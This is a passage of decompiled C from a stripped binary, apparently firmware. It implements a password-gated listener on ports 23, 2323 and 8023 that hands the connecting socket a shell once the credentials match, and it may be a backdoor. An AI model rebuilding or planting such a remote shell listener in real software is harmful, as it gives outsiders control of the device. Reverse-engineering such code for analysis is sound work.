  iVar4 = FUN_0002ef5c();
  if (iVar4 == 0) {
    return;
  }
  local_2c[0] = iVar3;
  pcVar5 = (char *)FUN_0002ef5c();
  if ((pcVar5 != (char *)0x0) && (*pcVar5 != '\0')) {
    FUN_00044878(auStack_324,0x154,DAT_0001b2f8,pcVar5,DAT_0001b2f4);
    iVar4 = FUN_00044828(auStack_324,DAT_0001b2fc);
    if (iVar4 != 0) {
      iVar13 = FUN_00046700(iVar4,DAT_0001b300,local_2c);
      if (iVar13 != 1) {
        local_2c[0] = iVar3;
      }
      FUN_000444bc(iVar4);
      iVar3 = local_2c[0];
      if (1 < local_2c[0]) goto LAB_0001a64c;
    }
  }
  iVar3 = -1;
LAB_0001a64c:
  iVar4 = FUN_00018798(iVar3);
  if ((iVar4 == 0) || (iVar4 = FUN_0003d214(iVar3), iVar4 == 0)) {
    iVar3 = FUN_000418e8(&local_34);
    if (iVar3 == 0) {
      iVar3 = FUN_0004c740();
      if (iVar3 == 0) {
        FUN_0004ce30(local_34);
        FUN_00041f2c();
        FUN_00049f9c(0x11,0);
        FUN_00049f9c(1,1);
        FUN_00049f9c(0xd,1);
        pcVar5 = (char *)FUN_0002ef5c();
        if ((pcVar5 != (char *)0x0) && (*pcVar5 != '\0')) {
          FUN_00044878(auStack_324,0x154,DAT_0001b2f8,pcVar5,DAT_0001b304);
          iVar3 = FUN_0004cec0(auStack_324,0x42,0x180);
          if (-1 < iVar3) {
            iVar4 = FUN_00041400(iVar3,6);
            if (iVar4 == 0) {
              FUN_00019e84(abStack_cd);
              local_60[2] = 0xffffffff;
              local_60[0] = 0xffffffff;
              local_60[1] = 0xffffffff;
              FUN_00018a28(local_60);
              pbVar14 = (byte *)-((int)~local_60[0] >> 0x1f);
              if (-1 < (int)local_60[1]) {
                pbVar14 = pbVar14 + 1;
              }
              if (-1 < (int)local_60[2]) {
                pbVar14 = pbVar14 + 1;
              }
              pcVar5 = (char *)FUN_0002ef5c();
              if ((pcVar5 != (char *)0x0) && (*pcVar5 != '\0')) {
                uVar6 = DAT_0001b30c;
                FUN_00044878(auStack_324,0x154,DAT_0001b2f8,pcVar5,DAT_0001b30c);
                acStack_10e[1] = '\0';
                iVar3 = 0;
                iVar4 = 0;
                do {
                  if (-1 < *(int *)((int)local_60 + iVar3 * 2)) {
                    iVar13 = FUN_00044878(acStack_10e + iVar4 + 1,0x40 - iVar4,DAT_0001b310,
                                          *(undefined2 *)(iVar3 + DAT_0001b32c),uVar6);
                    iVar4 = iVar4 + iVar13;
                  }
                  iVar3 = iVar3 + 2;
                } while (iVar3 != 6);
                FUN_00018860(auStack_324,acStack_10e + 1,0x180);
              }
              local_32c = acStack_10e + 1;
              uVar6 = FUN_0004cba4();
              pcVar5 = (char *)FUN_0002ef5c();
              if ((pcVar5 != (char *)0x0) && (*pcVar5 != '\0')) {
                FUN_00044878(auStack_324,0x154,DAT_0001b2f8,pcVar5,DAT_0001b2f4);
                FUN_00044878(auStack_8c,0x20,DAT_0001b308,uVar6);
                FUN_00018860(auStack_324,auStack_8c,0x180);
              }
              local_60[5] = FUN_0004cba4();
              local_48 = pbVar14;
              FUN_0004cf50(local_30,local_60 + 5,8);
              FUN_0004ce30(local_30);
              FUN_0001a024(abStack_cd);
              iVar3 = FUN_000420dc(0);
              local_ac[7] = 0;
              local_ac[0] = 0;
              local_ac[1] = 0;
              local_ac[2] = 0;
              local_ac[3] = 0;
              local_ac[4] = 0;
              local_ac[5] = 0;
              local_ac[6] = 0;
              while( true ) {
                while( true ) {
                  uVar7 = local_60[0];
                  local_1d0[0] = 0;
                  iVar4 = 4;
                  do {
                    *(undefined4 *)(iVar4 + (int)local_1d0) = 0;
                    iVar4 = iVar4 + 4;
                  } while (iVar4 != 0x80);
                  if (((int)local_60[0] < 0) ||
                     (bVar16 = (int)local_60[0] < 0,
                     local_1d0[local_60[0] >> 5] =
                          local_1d0[local_60[0] >> 5] | 1 << (local_60[0] & 0x1f), bVar16)) {
                    uVar7 = 0xffffffff;
                  }
                  uVar10 = local_60[1];
                  if ((-1 < (int)local_60[1]) &&
                     (local_1d0[local_60[1] >> 5] =
                           local_1d0[local_60[1] >> 5] | 1 << (local_60[1] & 0x1f),
                     (int)uVar7 < (int)uVar10)) {
                    uVar7 = uVar10;
                  }
                  uVar10 = local_60[2];
                  if ((-1 < (int)local_60[2]) &&
                     (local_1d0[local_60[2] >> 5] =
                           local_1d0[local_60[2] >> 5] | 1 << (local_60[2] & 0x1f),
                     (int)uVar7 < (int)uVar10)) {
                    uVar7 = uVar10;
                  }
                  if (-1 < (int)uVar7) break;
                  FUN_0004ccdc(0x1e);
                  FUN_0001a024(abStack_cd);
                  FUN_00018a28(local_60);
                  pcVar5 = (char *)FUN_0002ef5c();
                  if ((pcVar5 != (char *)0x0) && (*pcVar5 != '\0')) {
                    uVar6 = DAT_0001b30c;
                    FUN_00044878(auStack_324,0x154,DAT_0001b2f8,pcVar5,DAT_0001b30c);
                    iVar4 = 0;
                    acStack_10e[1] = '\0';
                    if (-1 < (int)local_60[0]) {
                      iVar4 = FUN_00044878(acStack_10e + 1,0x40,DAT_0001b310,0x17,uVar6);
                    }
                    if (-1 < (int)local_60[1]) {
                      iVar13 = FUN_00044878(acStack_10e + iVar4 + 1,0x40 - iVar4,DAT_0001b310,0x913,
                                            uVar6);
                      iVar4 = iVar4 + iVar13;
                    }
                    if (-1 < (int)local_60[2]) {
                      FUN_00044878(acStack_10e + iVar4 + 1,0x40 - iVar4,DAT_0001b310,0x1f57,uVar6);
                    }
                    FUN_00018860(auStack_324,acStack_10e + 1,0x180);
                  }
                }
                iVar13 = 0;
                local_60[3] = 5;
                local_60[4] = 0;
                iVar4 = FUN_00041df0(uVar7 + 1,local_1d0,0,0,local_60 + 3);
                if (0 < iVar4) break;
                if ((iVar4 != 0) && (piVar9 = (int *)FUN_00042ab8(), *piVar9 != 4)) {
                  FUN_0004ccdc(1);
                }
LAB_0001ab2c:
                if ((0 < local_ac[0]) &&
                   (iVar4 = FUN_00042258(local_ac[0],0,1), iVar4 == local_ac[0])) {
                  local_ac[0] = 0;
                }
                if ((0 < local_ac[1]) &&
                   (iVar4 = FUN_00042258(local_ac[1],0,1), iVar4 == local_ac[1])) {
                  local_ac[1] = 0;
                }
                if ((0 < local_ac[2]) &&
                   (iVar4 = FUN_00042258(local_ac[2],0,1), iVar4 == local_ac[2])) {
                  local_ac[2] = 0;
                }
                if ((0 < local_ac[3]) &&
                   (iVar4 = FUN_00042258(local_ac[3],0,1), iVar4 == local_ac[3])) {
                  local_ac[3] = 0;
                }
                if ((0 < local_ac[4]) &&
                   (iVar4 = FUN_00042258(local_ac[4],0,1), iVar4 == local_ac[4])) {
                  local_ac[4] = 0;
                }
                if ((0 < local_ac[5]) &&
                   (iVar4 = FUN_00042258(local_ac[5],0,1), iVar4 == local_ac[5])) {
                  local_ac[5] = 0;
                }
                if ((0 < local_ac[6]) &&
                   (iVar4 = FUN_00042258(local_ac[6],0,1), iVar4 == local_ac[6])) {
                  local_ac[6] = 0;
                }
                if ((0 < local_ac[7]) &&
                   (iVar4 = FUN_00042258(local_ac[7],0,1), iVar4 == local_ac[7])) {
                  local_ac[7] = 0;
                }
                iVar4 = FUN_000420dc(0);
                if (0x3b < iVar4 - iVar3) {
                  FUN_0001a024(abStack_cd);
                  FUN_00018a28(local_60);
                  pcVar5 = (char *)FUN_0002ef5c();
                  if ((pcVar5 != (char *)0x0) && (*pcVar5 != '\0')) {
                    uVar6 = DAT_0001b30c;
                    FUN_00044878(auStack_324,0x154,DAT_0001b2f8,pcVar5,DAT_0001b30c);
                    if ((int)local_60[0] < 0) {
                      pbVar14 = local_14d + 1;
                    }
                    local_14d[0] = 0;
                    if ((int)local_60[0] < 0) {
                      iVar3 = 0;
                      pbVar14 = pbVar14 + -1;
                    }
                    else {
                      pbVar14 = local_14d;
                      iVar3 = FUN_00044878(pbVar14,0x40,DAT_0001b310,0x17,uVar6);
                    }
                    if (-1 < (int)local_60[1]) {
                      iVar4 = FUN_00044878(pbVar14 + iVar3,0x40 - iVar3,DAT_0001b310,0x913,uVar6);
                      iVar3 = iVar3 + iVar4;
                    }
                    if (-1 < (int)local_60[2]) {
                      FUN_00044878(pbVar14 + iVar3,0x40 - iVar3,DAT_0001b310,0x1f57,uVar6);
                    }
                    FUN_00018860(auStack_324,pbVar14,0x180);
                  }
                  iVar3 = FUN_000420dc(0);
                }
              }
LAB_0001aa5c:
              uVar7 = *(uint *)(iVar13 + (int)local_60);
              if (((-1 < (int)uVar7) && (((int)local_1d0[uVar7 >> 5] >> (uVar7 & 0x1f) & 1U) != 0))
                 && (iVar4 = FUN_00049874(uVar7,0,0), -1 < iVar4)) {
                if (local_ac[0] < 1) {
                  pbVar14 = (byte *)0x0;
LAB_0001acc8:
                  iVar8 = FUN_0004c740();
                  if (iVar8 == 0) {
                    iVar3 = 0;
                    do {
                      iVar13 = iVar3;
                      if (-1 < *(int *)(iVar13 + (int)local_60)) {
                        FUN_0004ce30();
                      }
                      iVar3 = iVar13 + 4;
                    } while (iVar13 + 4 != 0xc);
                    iVar13 = iVar13 + -8;
                    local_6c = iVar13;
                    local_68 = iVar13;
                    local_64 = iVar13;
                    FUN_00049d30(iVar4,DAT_0001b314,6,0x4000);
                    FUN_000194d0(iVar4,DAT_0001b318);
                    do {
                      FUN_000194d0(iVar4,DAT_0001b31c);
                      iVar3 = FUN_00019584(iVar4,acStack_10e + 1,0x40,8000,&local_6c);
                      if (iVar3 < 1) break;
                      if (acStack_10e[1] == '\t' || acStack_10e[1] == ' ') {
                        pcVar5 = acStack_10e + 1;
                        do {
                          pcVar5 = pcVar5 + 1;
                        } while (*pcVar5 == '\t' || *pcVar5 == ' ');
                        if (pcVar5 != local_32c) {
                          iVar3 = FUN_00047ca0(pcVar5);
                          thunk_FUN_0003cfdc(acStack_10e + 1,pcVar5,iVar3 + 1);
                        }
                      }
                      iVar3 = FUN_00047ca0(acStack_10e + 1);
                      if ((iVar3 != 0) && (acStack_10e[iVar3] == '\t' || acStack_10e[iVar3] == ' '))
                      {
                        pcVar5 = acStack_10e + iVar3 + 1;
                        do {
                          pcVar5[-1] = '\0';
                          if (pcVar5 == acStack_10e + 2) break;
                          pcVar1 = pcVar5 + -2;
                          pcVar5 = pcVar5 + -1;
                        } while (*pcVar1 == '\t' || *pcVar1 == ' ');
                      }
                      FUN_000194d0(iVar4,DAT_0001b320);
                      iVar3 = FUN_00019584(iVar4,local_14d,0x40,8000,&local_6c);
                      if (iVar3 < 1) break;
                      uVar10 = FUN_00047ca0(acStack_10e + 1);
                      uVar11 = FUN_00047ca0(abStack_cd);
                      uVar7 = uVar11;
                      if (uVar10 <= uVar11) {
                        uVar7 = uVar10;
                      }
                      uVar15 = (uVar11 ^ uVar10) & 0xff;
                      if (uVar7 != 0) {
                        uVar12 = 0;
                        do {
                          pbVar14 = abStack_cd + uVar12;
                          iVar3 = uVar12 + 1;
                          uVar12 = uVar12 + 1;
                          uVar15 = uVar15 | (byte)(*pbVar14 ^ acStack_10e[iVar3]);
                        } while (uVar12 != uVar7);
                      }
                      if (uVar15 == 0 && uVar10 == uVar11) {
                        uVar10 = FUN_00047ca0(local_14d);
                        uVar11 = FUN_00047ca0(local_bd);
                        uVar7 = uVar11;
                        if (uVar10 <= uVar11) {
                          uVar7 = uVar10;
                        }
                        uVar15 = (uVar11 ^ uVar10) & 0xff;
                        if (uVar7 != 0) {
                          pbVar14 = abStack_cd;
                          uVar12 = 0;
                          do {
                            pbVar2 = local_14d + uVar12;
                            uVar12 = uVar12 + 1;
                            uVar15 = uVar15 | pbVar14[0x10] ^ *pbVar2;
                            pbVar14 = pbVar14 + 1;
                          } while (uVar12 != uVar7);
                        }
                        if (uVar15 == 0 && uVar10 == uVar11) {
                          FUN_00047be0(local_14d,0,0x40);
                          FUN_000194d0(iVar4,DAT_0001b318);
                          iVar3 = 3;
                          do {
                            if (iVar3 != iVar4) {
                              FUN_0004ce30(iVar3);
                            }
                            iVar3 = iVar3 + 1;
                          } while (iVar3 != 0x40);
                          FUN_000413c0(iVar4,0);
                          FUN_000413c0(iVar4,1);
                          FUN_000413c0(iVar4,2);
                          if (2 < iVar4) {
                            FUN_0004ce30(iVar4);
                          }
                          thunk_FUN_0004b758(DAT_0001b334,DAT_0001b330,1);
                          thunk_FUN_0004b758(DAT_0001b33c,DAT_0001b338,1);
                          thunk_FUN_0004b758(DAT_0001b344,DAT_0001b340,1);
                          thunk_FUN_0004b758(DAT_0001b34c,DAT_0001b348,1);
                          FUN_0004be30(DAT_0001b358,DAT_0001b350,DAT_0001b354,0);
                          FUN_0004be30(DAT_0001b360,DAT_0001b35c,DAT_0001b354,0);
                          FUN_0004be30(DAT_0001b368,DAT_0001b364,DAT_0001b350,DAT_0001b354,0);
                          FUN_0004be30(DAT_0001b36c,DAT_0001b350,DAT_0001b354,0);
                    /* WARNING: Subroutine does not return */
                          FUN_0004125c(1);
                        }
                      }
                      FUN_00047be0(local_14d,0,0x40);
                      iVar13 = iVar13 + 1;
                      FUN_000194d0(iVar4,DAT_0001b324);
                    } while (iVar13 != 3);
                    FUN_000194d0(iVar4,DAT_0001b328);
                    FUN_0004ce30(iVar4);
                    goto LAB_0001a6dc;
                  }
                  if (0 < iVar8) {
                    local_ac[(int)pbVar14] = iVar8;
                    FUN_0004ce30(iVar4);
                    goto LAB_0001ab20;
                  }
                }
                else {
                  if (local_ac[1] < 1) {
                    pbVar14 = (byte *)0x1;
                    goto LAB_0001acc8;
                  }
                  if (local_ac[2] < 1) {
                    pbVar14 = (byte *)0x2;
                    goto LAB_0001acc8;
                  }
                  if (local_ac[3] < 1) {
                    pbVar14 = (byte *)0x3;
                    goto LAB_0001acc8;
                  }
                  if (local_ac[4] < 1) {
                    pbVar14 = (byte *)0x4;
                    goto LAB_0001acc8;
                  }
                  if (local_ac[5] < 1) {
                    pbVar14 = (byte *)0x5;
                    goto LAB_0001acc8;
                  }
                  if (local_ac[6] < 1) {
                    pbVar14 = &DAT_00000006;
                    goto LAB_0001acc8;
                  }
                  if (local_ac[7] < 1) {
                    pbVar14 = (byte *)0x7;
                    goto LAB_0001acc8;
                  }
                }
                FUN_0004ce30(iVar4);
              }
LAB_0001ab20:
              iVar13 = iVar13 + 4;
              if (iVar13 == 0xc) goto LAB_0001ab2c;
              goto LAB_0001aa5c;
            }
            FUN_0004ce30(iVar3);
          }
        }
LAB_0001a6dc:
                    /* WARNING: Subroutine does not return */
        FUN_0004125c(0);
      }
      FUN_0004ce30(local_30);
      if (0 < iVar3) {
        local_44 = local_34;
        local_3e = 0;
        local_40 = 1;
        iVar3 = FUN_00041968(&local_44,1,4000);
        if (((0 < iVar3) && (iVar3 = FUN_0004cfe0(local_34,local_3c,8), iVar3 == 8)) &&
           (1 < local_3c[0])) {
          *DAT_0001b2f0 = local_3c[0];
        }
      }
      FUN_0004ce30(local_34);
    }
  }
  else {
    *DAT_0001b2f0 = iVar3;
  }
  return;
}

